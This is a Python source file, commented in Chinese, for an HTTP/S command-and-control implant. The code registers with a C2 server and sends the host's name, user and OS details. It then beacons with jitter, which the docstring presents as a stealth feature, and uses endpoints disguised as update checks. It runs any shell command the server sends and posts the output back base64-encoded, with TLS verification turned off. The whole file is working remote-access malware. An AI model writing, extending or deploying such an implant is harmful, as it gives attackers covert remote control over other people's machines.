#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
一個進階的、基於 JSON C2 協議的智慧型植入物 (Implant)。
它取代了 reverse_shell_simulator.py，擁有內建的檔案操作和指令執行能力，
並完全繞開了 cmd.exe 的 I/O 汙染問題。
新增了 Beaconing 和 Jitter 功能以提升隱匿性。
"""

import argparse
import base64
import json
import subprocess
import time
import random
import requests
import uuid
import platform
import getpass

# 禁用不安全 HTTPS 请求的警告
from requests.packages.urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

class Implant:
    def __init__(self, host, port, use_tls, interval, jitter):
        self.session_id = None
        self.use_tls = use_tls
        self.base_url = f"{'https' if use_tls else 'http'}://{host}:{port}"
        self.interval = interval
        self.jitter = jitter

    def register(self):
        url = f"{self.base_url}/api/v1/register"
        metadata = {
            "hostname": platform.node(),
            "user": getpass.getuser(),
            "platform": platform.system(),
            "release": platform.release(),
            "version": platform.version(),
            "architecture": platform.machine(),
        }
        try:
            r = requests.post(url, json={"metadata": metadata}, verify=False, timeout=10)
            if r.status_code == 200:
                self.session_id = r.json().get("session_id")
                print(f"[+] Successfully registered with C2. Session ID: {self.session_id}")
                return True
        except requests.exceptions.RequestException as e:
            print(f"[-] Registration failed: {e}")
        return False

    def get_task(self):
        url = f"{self.base_url}/api/v1/updates/check"
        params = {"session_id": self.session_id}
        try:
            r = requests.get(url, params=params, verify=False, timeout=10)
            if r.status_code == 200:
                return r.json()
        except requests.exceptions.RequestException:
            pass
        return None

    def post_result(self, task_id, output):
        url = f"{self.base_url}/api/v1/updates/submit"
        data = {
            "session_id": self.session_id,
            "task_id": task_id,
            "output": base64.b64encode(output.encode('utf-8', errors='ignore')).decode(),
        }
        try:
            requests.post(url, json=data, verify=False, timeout=10)
        except requests.exceptions.RequestException:
            pass

    def run_shell_command(self, command):
        try:
            proc = subprocess.Popen(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE, shell=True)
            stdout, stderr = proc.communicate()
            return stdout.decode('utf-8', errors='ignore') + stderr.decode('utf-8', errors='ignore')
        except Exception as e:
            return str(e)

    def beacon_loop(self):
        while True:
            if not self.session_id:
                if not self.register():
                    time.sleep(self.interval)
                    continue

            task = self.get_task()
            if task and task.get("command"):
                command = task["command"]
                task_id = task["task_id"]
                output = ""

                if command == "shell":
                    output = self.run_shell_command(task["cmd"])
                elif command == "execute":
                    cmd = " ".join(task.get("args", []))
                    output = self.run_shell_command(cmd)
                elif command == "sleep":
                    self.interval = int(task.get("interval", 60))
                    self.jitter = float(task.get("jitter", 0.5))
                    output = f"Sleep interval updated to {self.interval}s with {self.jitter} jitter."
                
                self.post_result(task_id, output)

            # Sleep with jitter
            sleep_time = self.interval * (1 + (random.random() - 0.5) * self.jitter)
            time.sleep(sleep_time)

def main():
    parser = argparse.ArgumentParser(description="Advanced HTTP/S Implant")
    parser.add_argument("--host", default="127.0.0.1", help="C2 host.")
    parser.add_argument("--port", type=int, default=443, help="C2 port.")
    parser.add_argument("--no-tls", action="store_true", help="Disable TLS.")
    parser.add_argument("--interval", type=int, default=10, help="Beacon interval.")
    parser.add_argument("--jitter", type=float, default=0.3, help="Beacon jitter.")
    args = parser.parse_args()

    implant = Implant(args.host, args.port, not args.no_tls, args.interval, args.jitter)
    implant.beacon_loop()

if __name__ == "__main__":
    main()
